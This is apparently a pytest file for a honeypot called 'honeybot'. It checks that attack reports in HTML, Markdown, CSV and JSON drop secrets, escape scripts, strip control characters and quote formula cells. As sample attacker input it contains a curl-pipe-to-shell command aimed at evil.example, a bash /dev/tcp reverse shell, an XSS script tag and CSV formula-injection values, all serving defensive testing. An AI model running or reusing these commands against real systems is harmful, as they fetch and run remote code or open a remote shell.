from __future__ import annotations

import json

from honeybot.cli import main
from honeybot.reconstruct import normalize, reconstruct
from honeybot.report import render_csv, render_html, render_markdown, render_report, report_json
from honeybot.store import Store

SECRET = "s3cr3t-report"


async def test_report_files_keep_attacks_and_drop_secrets(tmp_path):
    store = Store(tmp_path / "t.db", 8)
    await store.start()
    try:
        assert await store.open_session("aaa111", "203.0.113.10", 40000, 22, "ssh")
        await store.add_auth("aaa111", "root", SECRET, "password", True)
        raw = "curl http://evil.example/a.sh | sh\x1b[31m"
        await store.add_command("aaa111", raw, "exec", normalize(raw), 0)
        await store.add_command(
            "aaa111",
            "<script>alert(1)</script>",
            "shell",
            normalize("<script>alert(1)</script>"),
            0,
        )
        await store.upsert_ip(
            {
                "ip": "203.0.113.10",
                "asn": "64500",
                "org": "Evil Net",
                "country": "DE",
                "city": "Berlin",
                "isp": "Evil ISP",
                "spamhaus": "listed",
                "abuse_score": 80,
                "abuse_reports": 4,
            }
        )
        await _finish(store, "aaa111", banner="SSH-2.0-scanner", bytes_in=40)
        assert await store.open_session("bbb222", "203.0.113.11", 40001, 80, "http")
        await store.add_http("bbb222", "GET", "/.env", "x=1", "{}", "", 404)
        await _finish(store, "bbb222")
        await store.add_event("", "limit", "198.51.100.5")
        data = await store.report()
    finally:
        await store.stop()

    assert data["sessions"] == 2
    assert data["spamhaus_listed"] == 1
    assert data["auth"]["attempts"] == 1
    assert data["auth"]["accepted"] == 1
    assert data["timeline"]
    assert sum(row["n"] for row in data["timeline"]) == 2
    assert data["days"]
    assert sum(row["sessions"] for row in data["days"]) == 2
    assert data["notable"][0]["primary_intent"] == "fetch_and_run"
    assert any(row["path"] == "/.env" for row in data["top_paths"])
    assert data["events"][0]["kind"] == "limit"
    blob = json.dumps(data, ensure_ascii=False, default=str)
    assert SECRET not in blob

    html = render_html(data)
    markdown = render_markdown(data)
    csv_text = render_csv(data)
    payload = json.loads(report_json(data))
    for text in (html, markdown, csv_text, report_json(data)):
        assert SECRET not in text
        assert "\x1b" not in text
    assert "<script>" not in html
    assert "&lt;script&gt;" in html
    assert "скачать и запустить" in html
    assert "Evil Net" in html
    assert "AbuseIPDB 80" in html
    assert "198.51.100.5" in html
    assert "Content-Security-Policy" in html
    assert "script-src 'none'" in html
    assert "aaa111" in csv_text
    assert "bbb222" in csv_text
    assert payload["kind"] == "honeybot-report"
    assert payload["summary"]["sessions"] == 2
    assert payload["notable"][0]["commands"]
    assert payload["sessions_truncated"] is False
    assert "curl" in markdown
    assert "^[" in markdown
    assert "SSH-2.0-scanner" in html
    assert "пароль (password)" in html
    assert "404" in html
    assert "40 Б" in html
    assert "не исполнялась" in html
    assert payload["summary"]["open_sessions"] == 0
    assert payload["top_banners"][0]["banner"] == "SSH-2.0-scanner"
    assert payload["top_statuses"][0]["status"] == 404
    assert payload["days"][0]["sessions"] == 2
    assert "По дням" in html
    assert "id='day-" in html


def test_report_hides_binary_fragments():
    junk_user = "root\x04\ufffd"
    junk_cmd = "id\x04" + "\ufffd" * 20
    stats = {
        "sessions": 1,
        "unique_ips": 1,
        "spamhaus_listed": 0,
        "top_usernames": [{"username": junk_user, "n": 3}, {"username": "root", "n": 1}],
        "top_commands": [{"command": junk_cmd, "n": 2}, {"command": "uname", "n": 1}],
        "top_paths": [{"path": "/.env", "n": 1}],
        "top_banners": [
            {"banner": junk_cmd, "n": 4},
            {"banner": "SSH-2.0-OpenSSH_8.0", "n": 1},
        ],
        "top_auth_methods": [{"method": "password", "n": 1}],
        "top_statuses": [{"status": 404, "n": 2}],
        "session_rows": [
            {
                "id": "abc",
                "started_at": "t",
                "ip": "203.0.113.9",
                "proto": "ssh",
                "dst_port": 22,
                "username": junk_user,
                "summary": "Клиент прислал команду скачивания в оболочку.",
                "client_banner": "SSH-2.0-OpenSSH_8.0",
                "bytes_in": 40,
                "bytes_out": 10,
                "command_count": 1,
                "primary_intent": "banner_grab",
            }
        ],
    }
    html = render_html(stats)
    markdown = render_markdown(stats)
    csv_text = render_csv(stats)
    payload = json.loads(report_json(stats))
    for text in (html, markdown, csv_text, report_json(stats)):
        assert "\x04" not in text
        assert "\ufffd" not in text
        assert junk_user not in text
        assert junk_cmd not in text
    assert "неразборчиво" in html
    assert "root" in html
    assert "uname" in html
    assert "SSH-2.0-OpenSSH_8.0" in html
    assert "пароль (password)" in html
    assert "<td>404</td>" in html
    assert "40 Б" in html
    assert "#0b0b0e" in html
    assert "color-scheme: dark" in html
    assert payload["top_commands"] == [{"command": "uname", "n": 1}]
    assert payload["top_usernames"] == [{"username": "root", "n": 1}]
    assert payload["sessions"][0]["username"] == "неразборчиво"
    assert payload["sessions"][0]["banner"] == "SSH-2.0-OpenSSH_8.0"


def test_csv_quotes_formula_cells():
    text = render_csv(
        {
            "session_rows": [
                {
                    "id": "abc",
                    "summary": "=1+1",
                    "username": "+calc",
                    "command_count": 1,
                    "dst_port": 22,
                    "abuse_score": 3,
                }
            ]
        }
    )
    assert "'=1+1" in text
    assert "'+calc" in text
    assert text.startswith("\ufeff")


async def test_report_splits_activity_by_day(tmp_path, monkeypatch):
    from honeybot import store as store_mod

    stamps = iter(
        [
            "2026-10-07T18:51:00+00:00",
            "2026-10-07T18:51:01+00:00",
            "2026-10-07T18:51:02+00:00",
            "2026-10-07T18:51:03+00:00",
            "2026-10-12T11:56:00+00:00",
            "2026-10-12T11:56:01+00:00",
            "2026-10-12T11:56:02+00:00",
            "2026-10-12T11:56:03+00:00",
        ]
    )
    monkeypatch.setattr(store_mod, "utcnow", lambda: next(stamps, "2026-10-12T12:00:00+00:00"))
    store = Store(tmp_path / "t.db", 8)
    await store.start()
    try:
        assert await store.open_session("dayold", "157.245.47.90", 40000, 2222, "ssh")
        await store.add_command("dayold", "uname -a", "exec", normalize("uname -a"), 0)
        await store.upsert_ip({"ip": "157.245.47.90", "org": "DigitalOcean", "country": "US"})
        await _finish(store, "dayold", banner="SSH-2.0-Go", bytes_in=40)
        assert await store.open_session("daynew", "118.121.207.63", 40001, 6379, "redis")
        await store.add_command(
            "daynew",
            "bash -i >& /dev/tcp/8.8.8.8/4444",
            "exec",
            normalize("bash -i >& /dev/tcp/8.8.8.8/4444"),
            0,
        )
        await store.upsert_ip({"ip": "118.121.207.63", "org": "CHINANET", "country": "CN"})
        await _finish(store, "daynew", bytes_in=80)
        await store.add_event("daynew", "limit", "118.121.207.63")
        data = await store.report()
    finally:
        await store.stop()

    days = {row["day"]: row for row in data["days"]}
    assert set(days) == {"2026-10-07", "2026-10-12"}
    assert days["2026-10-07"]["sessions"] == 1
    assert days["2026-10-12"]["sessions"] == 1
    assert days["2026-10-12"]["notable"] == 1
    assert any(item["intent"] == "recon_host" for item in days["2026-10-07"]["top_intents"])
    html = render_html(data)
    markdown = render_markdown(data)
    payload = json.loads(report_json(data))
    assert "7 октября 2026" in html
    assert "12 октября 2026" in html
    assert "Сессий не было" in html
    assert "8 октября 2026" in html
    assert "id='day-2026-10-07'" in html
    assert "id='day-2026-10-12'" in html
    assert html.find("12 октября 2026") < html.find("7 октября 2026")
    assert "Лидер по сессиям: 157.245.47.90" in html
    assert "###" in markdown and "октября 2026" in markdown
    assert payload["days"][0]["day"] == "2026-10-12"
    assert payload["days"][1]["day"] == "2026-10-07"


def test_html_tables_do_not_glyph_wrap_or_hide_small_bars():
    html = render_html(
        {
            "sessions": 2,
            "unique_ips": 1,
            "spamhaus_listed": 0,
            "top_countries": [{"country": "US", "n": 1}],
            "top_cities": [],
            "top_intents": [
                {"intent": "recon_host", "n": 1174},
                {"intent": "auth_guess", "n": 2},
            ],
            "timeline": [{"bucket": "2026-10-12", "n": 3}],
            "timeline_unit": "day",
            "session_rows": [
                {
                    "id": "33c1924f8905",
                    "started_at": "2026-10-12T12:47:05+00:00",
                    "ip": "221.203.142.26",
                    "proto": "ssh",
                    "dst_port": 2222,
                    "primary_intent": "fetch_and_run",
                    "summary": (
                        "Метки: fetch_and_run. Команда записана. "
                        "Фрагмент: uname -a; echo -e \"\\x61\"; -----BEGIN OPENSSH PR"
                    ),
                    "client_banner": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/90",
                }
            ],
            "notable": [
                {
                    "id": "33c1924f8905",
                    "primary_intent": "fetch_and_run",
                    "summary": (
                        "Метки: fetch_and_run. Команда записана. "
                        "Фрагмент: uname -a; echo -e \"\\x61\"; -----BEGIN OPENSSH PR"
                    ),
                    "commands": ["uname -a; echo -e \"\\x61\""],
                }
            ],
        }
    )
    body, _, footer = html.partition("<footer>")
    assert "overflow-wrap: anywhere" not in html
    assert "white-space: nowrap" in html
    assert "width: max-content" in html
    assert "width:0%" not in html
    assert "width:3%" in html
    assert "Фрагмент:" not in body
    assert "Команда записана" in body
    assert "uname -a" in body
    assert "Города" not in body
    assert "Страны" in body
    assert "Столбцы по дням. Показаны последние 48" not in body
    assert "ещё идёт" in body
    markdown = render_markdown(
        {
            "session_rows": [
                {
                    "id": "abc",
                    "summary": "Метки: x. Предложение. Фрагмент: curl http://evil",
                }
            ]
        }
    )
    assert "Предложение" in markdown
    assert "Фрагмент: curl" not in markdown.split("## Журнал")[0]


def test_html_survives_plain_stats_and_controls():
    html = render_html(
        {
            "sessions": 1,
            "unique_ips": 1,
            "spamhaus_listed": 0,
            "top_countries": [{"country": "US\x1b[2J", "n": 1}],
            "top_orgs": [],
            "top_ports": [],
            "top_commands": [{"command": "id\x1b[0m", "n": 1}],
            "recent": [],
        }
    )
    assert "Отчёт по атакам" in html
    assert "\x1b" not in html
    assert "US^[" in html


def test_unknown_report_format_is_rejected():
    try:
        render_report("pdf", {})
    except ValueError as exc:
        assert "html" in str(exc)
    else:
        raise AssertionError("чужой формат не должен проходить")


def test_cli_report_writes_html_and_rejects_pdf(tmp_path):
    missing = tmp_path / "no-such-config.toml"
    db = tmp_path / "t.db"
    out = tmp_path / "out.html"
    code = main(
        [
            "--config",
            str(missing),
            "--db",
            str(db),
            "report",
            "--format",
            "html",
            "--output",
            str(out),
        ]
    )
    assert code == 0
    text = out.read_text(encoding="utf-8")
    assert "Отчёт по атакам" in text
    assert "вся история" in text
    refused = main(
        ["--config", str(missing), "--db", str(db), "report", "--format", "pdf"]
    )
    assert refused == 2


def test_cli_report_json_on_stdout(tmp_path, capsys):
    code = main(
        [
            "--config",
            str(tmp_path / "missing.toml"),
            "--db",
            str(tmp_path / "t.db"),
            "report",
            "--format",
            "json",
        ]
    )
    assert code == 0
    payload = json.loads(capsys.readouterr().out)
    assert payload["kind"] == "honeybot-report"
    assert payload["summary"]["sessions"] == 0


async def _finish(store: Store, session_id: str, banner: str = "", bytes_in: int = 0) -> None:
    bundle = await store.bundle(session_id)
    result = reconstruct(bundle)
    await store.finish(
        session_id,
        result.primary,
        result.summary,
        result.command_tags,
        result.http_tags,
        bytes_in=bytes_in,
        banner=banner,
    )
    if session_id == "aaa111":
        assert result.primary == "fetch_and_run"
